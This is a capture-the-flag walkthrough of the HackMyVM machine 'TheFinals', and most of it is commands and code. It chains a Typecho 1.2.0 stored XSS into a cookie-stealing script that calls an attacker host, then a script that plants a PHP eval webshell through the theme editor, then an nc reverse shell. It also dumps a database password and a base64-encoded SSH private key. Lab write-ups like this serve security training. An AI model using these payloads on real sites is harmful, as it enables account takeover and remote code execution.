---
date: 2025-05-02T11:48:18+08:00
title : 'HackMyVM-TheFinals'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
[23:48:10] dingtom@192.168.31.187:~ $ nmap -sn 192.168.31.1/24 --min-rate 10000
Starting Nmap 7.95 ( https://nmap.org ) at 2025-05-01 23:48 EDT
Nmap scan report for xiaoqiang (192.168.31.1)
Host is up (0.0033s latency).
MAC Address: 50:88:11:78:12:5A (Beijing Xiaomi Mobile Software)
Nmap scan report for DingTom-Com (192.168.31.15)
Host is up (0.000052s latency).
MAC Address: 2C:7B:A0:D8:F5:72 (Intel Corporate)
Nmap scan report for Xiaomi-14 (192.168.31.27)
Host is up (0.058s latency).
MAC Address: 12:D2:CB:59:43:17 (Unknown)
Nmap scan report for thefinals.hmv (192.168.31.59)
Host is up (0.00061s latency).
MAC Address: 08:00:27:72:DD:72 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Nmap scan report for kali (192.168.31.187)
Host is up.
Nmap done: 256 IP addresses (5 hosts up) scanned in 0.35 seconds
```

添加一下 /etc/hosts thefinals.hmv

进行目录扫描

```text
[23:49:56] dingtom@192.168.31.187:~ $ feroxbuster -u ' http://thefinals.hmv/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,html,txt,zip

404      GET        9l       31w      273c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET        7l     1210w    99961c http://thefinals.hmv/css/bootstrap.min.css
200      GET      219l      574w     8047c http://thefinals.hmv/js/jquery.lightbox.js
200      GET       44l      315w    34892c http://thefinals.hmv/images/sponsors/OSPUZE.png
200      GET       14l       87w    17394c http://thefinals.hmv/images/sponsors/ISEUL-T.png
200      GET       30l      236w    31064c http://thefinals.hmv/images/sponsors/VAIIYA.png
200      GET      133l      548w    51220c http://thefinals.hmv/images/sponsors/DISSUN.png
200      GET     1951l     5129w    55258c http://thefinals.hmv/js/bootstrap.js
200      GET        4l      155w     9707c http://thefinals.hmv/js/modernizr.js
200      GET      152l      952w   112541c http://thefinals.hmv/images/sponsors/CNS.png
200      GET        4l       48w    17780c http://thefinals.hmv/css/font-awesome.min.css
200      GET      458l     1009w     9095c http://thefinals.hmv/css/templatemo_style.css
200      GET     2809l     5012w    58380c http://thefinals.hmv/css/animate.css
200      GET      239l     1440w   122190c http://thefinals.hmv/images/sponsors/ALFAACTA.png
200      GET      517l     1589w    13393c http://thefinals.hmv/css/templatemo_misc.css
200      GET     2005l    11911w  1198818c http://thefinals.hmv/images/arena/arena-item2.jpg
301      GET        9l       28w      313c http://thefinals.hmv/images => http://thefinals.hmv/images/
200      GET        8l       27w     1253c http://thefinals.hmv/images/previous.png
200      GET        8l       27w     1437c http://thefinals.hmv/images/close.png
200      GET        7l       22w     1258c http://thefinals.hmv/images/next.png
200      GET       58l      358w    14266c http://thefinals.hmv/images/bx_loader.gif
200      GET     2003l    12284w  1165520c http://thefinals.hmv/images/arena/arena-item1.jpg
301      GET        9l       28w      318c http://thefinals.hmv/screenshots => http://thefinals.hmv/screenshots/
200      GET       92l      517w    55318c http://thefinals.hmv/screenshots/1745914746.png
200      GET       92l      517w    55318c http://thefinals.hmv/screenshots/1745915041.png
200      GET     2544l    16852w  1559797c http://thefinals.hmv/images/arena/arena-item3.jpg
301      GET        9l       28w      310c http://thefinals.hmv/css => http://thefinals.hmv/css/
301      GET        9l       28w      311c http://thefinals.hmv/blog => http://thefinals.hmv/blog/
200      GET    10065l    62746w  5550412c http://thefinals.hmv/images/arena/arena-item8.jpg
200      GET    15684l    88755w  7736441c http://thefinals.hmv/images/arena/arena-item4.jpg
200      GET      122l      290w     5097c http://thefinals.hmv/js/templatemo_custom.js
200      GET        1l      191w     7068c http://thefinals.hmv/js/jquery-migrate-1.2.1.min.js
200      GET       36l      130w     1118c http://thefinals.hmv/js/tabs.js
200      GET        6l     1215w    93111c http://thefinals.hmv/js/jquery-1.10.2.min.js
301      GET        9l       28w      309c http://thefinals.hmv/js => http://thefinals.hmv/js/
200      GET      366l     1423w    15280c http://thefinals.hmv/index.html
200      GET       74l      358w    17616c http://thefinals.hmv/images/loading.gif
200      GET       36l      273w    30394c http://thefinals.hmv/images/sponsors/ENGIMO.png
200      GET       18l      182w    23386c http://thefinals.hmv/images/sponsors/HOLTOW.png
200      GET       48l      309w    35266c http://thefinals.hmv/images/sponsors/VOLPE.png
200      GET       92l      517w    55318c http://thefinals.hmv/screenshots/1745915161.png
200      GET       96l      522w    55618c http://thefinals.hmv/screenshots/1745914921.png
200      GET       96l      522w    55618c http://thefinals.hmv/screenshots/1745915103.png
200      GET       92l      517w    55318c http://thefinals.hmv/screenshots/1745914861.png
200      GET      176l     1148w   127590c http://thefinals.hmv/screenshots/1745922181.png
200      GET      176l     1148w   127590c http://thefinals.hmv/screenshots/1745922061.png
200      GET      186l     1102w   127326c http://thefinals.hmv/screenshots/1745922121.png
200      GET       92l      517w    55318c http://thefinals.hmv/screenshots/1745914981.png
200      GET    14448l    83222w  6893932c http://thefinals.hmv/images/arena/arena-item6.jpg
200      GET     1474l     8858w   904753c http://thefinals.hmv/images/arena/arena-item5.jpg
301      GET        9l       28w      317c http://thefinals.hmv/blog/admin => http://thefinals.hmv/blog/admin/
200      GET    16413l    91609w  7562159c http://thefinals.hmv/images/arena/arena-item7.jpg
200      GET      366l     1423w    15280c http://thefinals.hmv/
200      GET      219l     1358w    18045c http://thefinals.hmv/blog/index.php
301      GET        9l       28w      312c http://thefinals.hmv/fonts => http://thefinals.hmv/fonts/
200      GET     1672l     2878w   118250c http://thefinals.hmv/fonts/FontAwesome.otf
200      GET      826l     3293w   102119c http://thefinals.hmv/fonts/fontawesome-webfont.ttf
200      GET      140l      929w    80701c http://thefinals.hmv/fonts/fontawesome-webfont.woff
200      GET       87l      404w     3147c http://thefinals.hmv/blog/install/SQLite.sql
200      GET        0l        0w        0c http://thefinals.hmv/blog/install/Pgsql.php
301      GET        9l       28w      319c http://thefinals.hmv/blog/install => http://thefinals.hmv/blog/install/
200      GET      195l     1051w    67938c http://thefinals.hmv/fonts/fontawesome-webfont.eot
200      GET      414l    29805w   202148c http://thefinals.hmv/fonts/fontawesome-webfont.svg
200      GET      130l      478w     3886c http://thefinals.hmv/blog/install/Pgsql.sql
200      GET      152l      457w     4255c http://thefinals.hmv/blog/install/Mysql.sql
200      GET        0l        0w        0c http://thefinals.hmv/blog/install/SQLite.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/install/Mysql.php
302      GET        0l        0w        0c http://thefinals.hmv/blog/install.php => http://thefinals.hmv/blog/
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/media.php => http://thefinals.hmv/blog/admin/welcome.php
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/category.php => http://thefinals.hmv/blog/admin/login.php?referer=http%3A%2F%2Fthefinals.hmv%2Fblog%2Fadmin%2Fcategory.php
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/profile.php => http://thefinals.hmv/blog/admin/login.php?referer=http%3A%2F%2Fthefinals.hmv%2Fblog%2Fadmin%2Fprofile.php
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/register.php => http://thefinals.hmv/blog/
200      GET        0l        0w        0c http://thefinals.hmv/blog/admin/copyright.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/admin/header.php
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/index.php => http://thefinals.hmv/blog/admin/login.php?referer=http%3A%2F%2Fthefinals.hmv%2Fblog%2Fadmin%2Findex.php
301      GET        9l       28w      321c http://thefinals.hmv/blog/admin/img => http://thefinals.hmv/blog/admin/img/
200      GET       33l      108w    10209c http://thefinals.hmv/blog/admin/img/editor@2x.png
200      GET       22l       75w     5208c http://thefinals.hmv/blog/admin/img/editor.png
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/user.php => http://thefinals.hmv/blog/admin/login.php?referer=http%3A%2F%2Fthefinals.hmv%2Fblog%2Fadmin%2Fuser.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/admin/menu.php
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/common.php => http://thefinals.hmv/blog/admin/welcome.php
200      GET        8l       43w     1997c http://thefinals.hmv/blog/admin/img/noscreen.png
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/themes.php => http://thefinals.hmv/blog/admin/login.php?referer=http%3A%2F%2Fthefinals.hmv%2Fblog%2Fadmin%2Fthemes.php
200      GET       16l       75w     5978c http://thefinals.hmv/blog/admin/img/icons.png
200      GET       67l      191w    11554c http://thefinals.hmv/blog/admin/img/icons@2x.png
200      GET       12l       42w     1309c http://thefinals.hmv/blog/admin/img/ajax-loader.gif
200      GET       10l      329w     4330c http://thefinals.hmv/blog/admin/img/typecho-logo.svg
200      GET        0l        0w        0c http://thefinals.hmv/blog/admin/footer.php
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/welcome.php => http://thefinals.hmv/blog/admin/login.php?referer=http%3A%2F%2Fthefinals.hmv%2Fblog%2Fadmin%2Fwelcome.php
200      GET      172l      443w     7233c http://thefinals.hmv/blog/admin/login.php
301      GET        9l       28w      321c http://thefinals.hmv/blog/admin/css => http://thefinals.hmv/blog/admin/css/
200      GET      341l      899w     6052c http://thefinals.hmv/blog/admin/css/normalize.css
200      GET      944l     5192w    45334c http://thefinals.hmv/blog/admin/css/style.css
200      GET      211l      991w     7119c http://thefinals.hmv/blog/admin/css/grid.css
200      GET       24l       96w      594c http://thefinals.hmv/blog/admin/css/install.css
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/plugins.php => http://thefinals.hmv/blog/admin/login.php?referer=http%3A%2F%2Fthefinals.hmv%2Fblog%2Fadmin%2Fplugins.php
301      GET        9l       28w      320c http://thefinals.hmv/blog/admin/js => http://thefinals.hmv/blog/admin/js/
200      GET        1l       83w     8238c http://thefinals.hmv/blog/admin/js/tokeninput.js
200      GET        1l      185w    17294c http://thefinals.hmv/blog/admin/js/typecho.js
200      GET      113l      612w    50381c http://thefinals.hmv/blog/admin/js/Moxie.swf
200      GET        1l      212w    17928c http://thefinals.hmv/blog/admin/js/hyperdown.js
200      GET        1l      225w    17649c http://thefinals.hmv/blog/admin/js/plupload.js
200      GET        1l      310w    37298c http://thefinals.hmv/blog/admin/js/timepicker.js
200      GET        1l      198w    17487c http://thefinals.hmv/blog/admin/js/purify.js
200      GET        1l      686w    71516c http://thefinals.hmv/blog/admin/js/jquery-ui.js
200      GET        1l       97w     6949c http://thefinals.hmv/blog/admin/js/paste.js
200      GET        1l      546w    40605c http://thefinals.hmv/blog/admin/js/pagedown.js
200      GET        1l     1228w    83387c http://thefinals.hmv/blog/admin/js/jquery.js
200      GET        1l     1846w   112724c http://thefinals.hmv/blog/admin/js/moxie.js
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/upgrade.php => http://thefinals.hmv/blog/admin/login.php?referer=http%3A%2F%2Fthefinals.hmv%2Fblog%2Fadmin%2Fupgrade.php
200      GET      282l     2494w    14974c http://thefinals.hmv/blog/LICENSE.txt
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/preview.php => http://thefinals.hmv/blog/admin/welcome.php
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/backup.php => http://thefinals.hmv/blog/admin/login.php?referer=http%3A%2F%2Fthefinals.hmv%2Fblog%2Fadmin%2Fbackup.php
301      GET        9l       28w      315c http://thefinals.hmv/blog/var => http://thefinals.hmv/blog/var/
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Value.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Error.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Request.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Base64.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Hook.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Client.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Message.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Exception.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Pingback.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Server.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Menu.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Init.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/IXR/Date.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/ExceptionHandle.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Base.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Security.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Options.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Notice.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Service.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Stat.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Register.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Backup.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Response.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Login.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Cookie.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Config.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Date.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/I18n.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Validate.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Request.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Exception.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Widget.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Router.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Feed.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Db.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Plugin.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Typecho/Common.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Utils/HyperDown.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Utils/PasswordHash.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Utils/Upgrade.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Utils/Markdown.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Utils/AutoP.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Utils/Helper.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Upload.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/ActionInterface.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Upgrade.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Archive.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/XmlRpc.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Logout.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Feedback.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Action.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/User.php
200      GET        0l        0w        0c http://thefinals.hmv/blog/var/Widget/Ajax.php
301      GET        9l       28w      315c http://thefinals.hmv/blog/usr => http://thefinals.hmv/blog/usr/
200      GET       69l     4346w    76783c http://thefinals.hmv/blog/usr/langs/en_US.mo
200      GET        0l        0w        0c http://thefinals.hmv/blog/admin/file-upload.php
302      GET        0l        0w        0c http://thefinals.hmv/blog/admin/extending.php => http://thefinals.hmv/blog/admin/welcome.php
```

可以看到是 Typecho 博客

在这里能得知版本号 http://thefinals.hmv/screenshots/

```text
Typecho 1.2.0
```

而且会不断的去截图新的后台页面

可以看到有 XSS

```text
http://xxxxxx/"></a><script>alert(1)</script><a/href="#
```

第一次使用 payload

```text
http://192.168.31.187:8000/cookie.js"></a><script/src=http://192.168.31.187:8000/cookie.js></script><a/href="#
```

![截图 1](assets/001.png)

![截图 2](assets/002.png)

![截图 3](assets/003.png)

```text
cookie.js
```

// 定义一个全局变量 website，值为一个具体的网址

```text
var website = " http://xss.xxxx.com";
```

// 声明并立即执行一个匿名函数

```text
(function() {
```

// 创建 Image 对象，并给它的 src 属性赋值为 website 和一些参数

```text
  (new Image()).src = website
    + "/?keepsession=1"
    + "&location=" + escape((function() {
      try {
```

// 尝试获取当前文档的 URL

```text
        return document.location.href;
      } catch (e) {
```

// 如果出错，返回一个空字符串

```text
        return '';
      }
    })())
    + "&toplocation=" + escape((function() {
      try {
```

// 尝试获取顶层窗口的 URL

```text
        return top.location.href;
      } catch (e) {
```

// 如果出错，返回一个空字符串

```text
        return '';
      }
    })())
    + "&cookie=" + escape((function() {
      try {
```

// 获取当前文档的 cookie

```text
        return document.cookie;
      } catch (e) {
```

// 如果出错，返回一个空字符串

```text
        return '';
      }
    })())
    + "&opener=" + escape((function() {
      try {
```

// 获取打开当前窗口的窗口的 URL

```text
        return (window.opener && window.opener.location.href) ? window.opener.location.href : '';
      } catch (e) {
```

// 如果出错，返回一个空字符串

```text
        return '';
      }
    })());
})();
```

可以窃取cookie

```text
shell.js

function step1(){
```

// 创建一个包含要注入的 iframe 的 HTML 字符串

```text
    var data2="<iframe id=\"testxss\" src=\"http://thefinals.hmv/blog/admin/theme-editor.php?theme=default&file=404.php\" width=\"0%\" height=\"0%\" onload=\"poc()\"></iframe>";
```

// 保存原网页内容

```text
    var oldata=document.body.innerHTML;
```

// 将注入的 iframe 添加到文档中

```text
    document.body.innerHTML=(oldata+data2);
}
```

// times 和 g_shell 变量用来跟踪 poc 函数执行的次数和是否已经成功注入 webshell

```text
var times=0;
var g_shell=0;

function poc(){
    // 如果执行次数 >= 10，或者已经成功注入 webshell，就不再执行
    if(times<=10){
```

// 获取要修改的 DOM 节点和触发“保存修改”操作的按钮

```text
        var htmldata=document.getElementById('testxss').contentWindow.document.getElementById('content');
        var btn=document.getElementById('testxss').contentWindow.document.getElementsByTagName('button');
```

// 保存要修改的原始数据，将要注入的 webshell 代码添加到末尾

```text
        olddatas=htmldata.innerText;
        htmldata.innerText=('<?php @eval($_REQUEST["shell"]);?>\n')+olddatas;
```

// 点击保存按钮，提交修改后的数据

```text
        btn[1].click();
```

// 增加 poc 函数的执行次数

```text
        times+=1;
```

// 如果已经成功注入 webshell，通过 AJAX 请求访问 webshell 接口

```text
        if(g_shell==1){
            var xhr1=new XMLHttpRequest();
            xhr1.open('get','/usr/themes/Kratos/404.php?shell=1');
            xhr1.send();
        }
        else{
            return 0;
        }
    }
}
```

// 在页面加载完成后执行 step1 函数

```text
step1();




http://192.168.31.187:8000/shell.js"></a><script/src=http://192.168.31.187:8000/shell.js></script><a/href="#

(apache:/var/www/html/blog/usr/themes/default) $ id
uid=102(apache) gid=103(apache) groups=82(www-data),103(apache),103(apache)

(apache:/var/www/html/blog/usr/themes/default) $ ls -la /bin | grep sh
lrwxrwxrwx    1 root     root            12 Apr  3 09:57 ash -> /bin/busybox
lrwxrwxrwx    1 root     root            12 Apr  3 09:57 fdflush -> /bin/busybox
lrwxrwxrwx    1 root     root            12 Apr  3 09:57 sh -> /bin/busybox
```

这个机器没有 bash 环境，但是有 python 环境

```text
nc 192.168.31.187 1234 -e /bin/ash
python -c 'import pty; pty.spawn("/bin/ash")'

/var/www/html/blog/usr/themes/default $ id
uid=102(apache) gid=103(apache) groups=82(www-data),103(apache),103(apache)

/var/www/html/blog $ cat config.inc.php
<?php
// site root path
define('__TYPECHO_ROOT_DIR__', dirname(__FILE__));

// plugin directory (relative path)
define('__TYPECHO_PLUGIN_DIR__', '/usr/plugins');

// theme directory (relative path)
define('__TYPECHO_THEME_DIR__', '/usr/themes');

// admin directory (relative path)
define('__TYPECHO_ADMIN_DIR__', '/admin/');

// register autoload
require_once __TYPECHO_ROOT_DIR__ . '/var/Typecho/Common.php';

// init
\Typecho\Common::init();

// config db
$db = new \Typecho\Db('Pdo_Mysql', 'typecho_');
$db->addServer(array (
  'host' => 'localhost',
  'port' => 3306,
  'user' => 'typecho_u',
  'password' => 'QLTkbviW71CSRZtGWIQdB6s',
  'charset' => 'utf8mb4',
  'database' => 'typecho_db',
  'engine' => 'InnoDB',
), \Typecho\Db::READ | \Typecho\Db::WRITE);
\Typecho\Db::set($db);
```

进去之后的hash跑不出来

```text
/home $ ls -la
total 20
drwxr-xr-x    5 root     root          4096 Apr  3 13:21 .
drwxr-xr-x   22 root     root          4096 Apr  3 11:48 ..
drwxr-sr-x    2 june     users         4096 Apr  3 17:00 june
drwx------    4 scotty   users         4096 Apr 23 17:28 scotty
drwx------    4 staff    users         4096 Apr  3 13:36 staff

/home/june $ cat user.flag
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwqpppqwmwqpppqwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwqpmJx)-<!l!<-(nCwpqwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwqpQ\!'           `>jZpwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwpmt,                 luqqwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwqqzi                    .?Lpqwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwpQ[.                       "tmpwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwpmf,                           >Xpqwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwqpX>                              '{0pwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwpQ}'               l>                ;xqqwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwpwj:                -mwt"                _Jpqwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwqpX<                  "(ZbQ?.               ^|Zpwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwp0{'                     lvppvl                !vqqwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwqwr:                        .]QbZ(`               .[Qpwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwqpY~                            :jqdU+                ,fwqwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwp01'                               +Udqj:                ~Ypqwwwwwwwwwwwwwww
wwwwwwwwwwwwwwqwr;               '_:                ^|ZbQ}.               ')Opwwwwwwwwwwwwww
wwwwwwwwwwwwqpU+                >zpQ}'                !cppc!                Inqqwwwwwwwwwwww
wwwwwwwwwwwpO)`               ,fmpwqpz>                .}0bm\^                ?Cpqwwwwwwwwww
wwwwwwwwwqqx;               '[Qpqwwwwpmf,                :rqdC_                "/mpwwwwwwwww
wwwwwwwqpJ_                izqqwwwwwwwwpQ}'                _Jdqx;                >zpqwwwwwww
wwwwwwpO(`               ,fmpwwwwwwwwwwwqpz>                ^\md01'               '}0pwwwwww
wwwwwmnI               '[Qpqwwwwwwwwwwwwwwpmf,                !cqpX<                :rmwwwww
wwwwwZcvccccccccccccccvUqqwwwwwwwwwwwwwwwwwwpQccccccccccccccccvXmwpmzcccccccccccccccvcOwwwww
wwwwwwqppppppppppppppppqwwwwwwwwwwwwwwwwwwwwwqpppppppppppppppppqwwwwqppppppppppppppppqwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww
wwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwwww

flag{4b5d61daf3e2e5ba57019f617012ad0919c2a6c29e11912aeadef2820be8f298}

/home/june $ cat message.txt
Contestants, gear up and get ready! Who's got the KEY? Who's got the the guts?
                                                              --- This BROADCAST has been hacked by CNS

/home/june $ cat /etc/passwd | grep sh
root:x:0:0:root:/root:/bin/sh
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
sshd:x:22:22:sshd:/dev/null:/sbin/nologin
june:x:1001:100::/home/june:/bin/ash
scotty:x:1002:100::/home/scotty:/bin/ash
staff:x:1000:100::/home/staff:/bin/ash

/home/june $ find / -user scotty 2>/dev/null| grep -v -i -E 'proc|sys|dev|run'
/home/scotty
/var/log/scotty-main.err
/var/log/scotty-main.log

/home/june $ cat /var/log/scotty-main.log
Broadcast to eth0 192.168.11.255:1337

thefinals:~/cns_boardcast$ cat main.py
import socket
import time
import netifaces
import base64

def send_udp_broadcast_to_all_interfaces(message, port=1337):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)

    try:
        interfaces = netifaces.interfaces()

        for iface in interfaces:
            if iface == 'lo':
                continue
            if_addrs = netifaces.ifaddresses(iface)

            if netifaces.AF_INET in if_addrs:
                for addr_info in if_addrs[netifaces.AF_INET]:
                    broadcast_addr = addr_info.get('broadcast')
                    if broadcast_addr:
                        data = message.encode('utf-8')
                        sock.sendto(data, (broadcast_addr, port))
                        print(f"Broadcast to {iface} {broadcast_addr}:{port}")
                    else:
                        print(f"Cannot broadcast on {iface}")

    except Exception as e:
        print(f"Cannot broadcast caused {e}")

    finally:
        sock.close()

if __name__ == "__main__":
    with open("/home/scotty/.ssh/id_ed25519", "rb") as key_file:
        key_data = key_file.read()
        base64_key = base64.b64encode(key_data).decode('utf-8')

    while True:
        send_udp_broadcast_to_all_interfaces(base64_key)
        time.sleep(5)

/home/june $ nc -u -lnvp 1337
listening on [::]:1337 ...
connect to [::ffff:192.168.31.255]:1337 from [::ffff:192.168.31.59]:52059 ([::ffff:192.168.31.59]:52059)
LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwpReU5UVXhPUUFBQUNBMXduMDk0cGhPcXNmYm8rbzNDQllpTjN4QTE2eW1LU2JYMlVZMzJ4L0FFd0FBQUpnRGMvWVVBM1AyCkZBQUFBQXR6YzJndFpXUXlOVFV4T1FBQUFDQTF3bjA5NHBoT3FzZmJvK28zQ0JZaU4zeEExNnltS1NiWDJVWTMyeC9BRXcKQUFBRUN2N2tmZW9YT1FDaTVDUklXZEhpRFQ1dXBLeVkzdlF4QWxLbXhFUXpSWkxEWENmVDNpbUU2cXg5dWo2amNJRmlJMwpmRURYcktZcEp0ZlpSamZiSDhBVEFBQUFFbkp2YjNSQWRHaGxabWx1WVd4ekxtaHRkZ0VDQXc9PQotLS0tLUVORCBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K

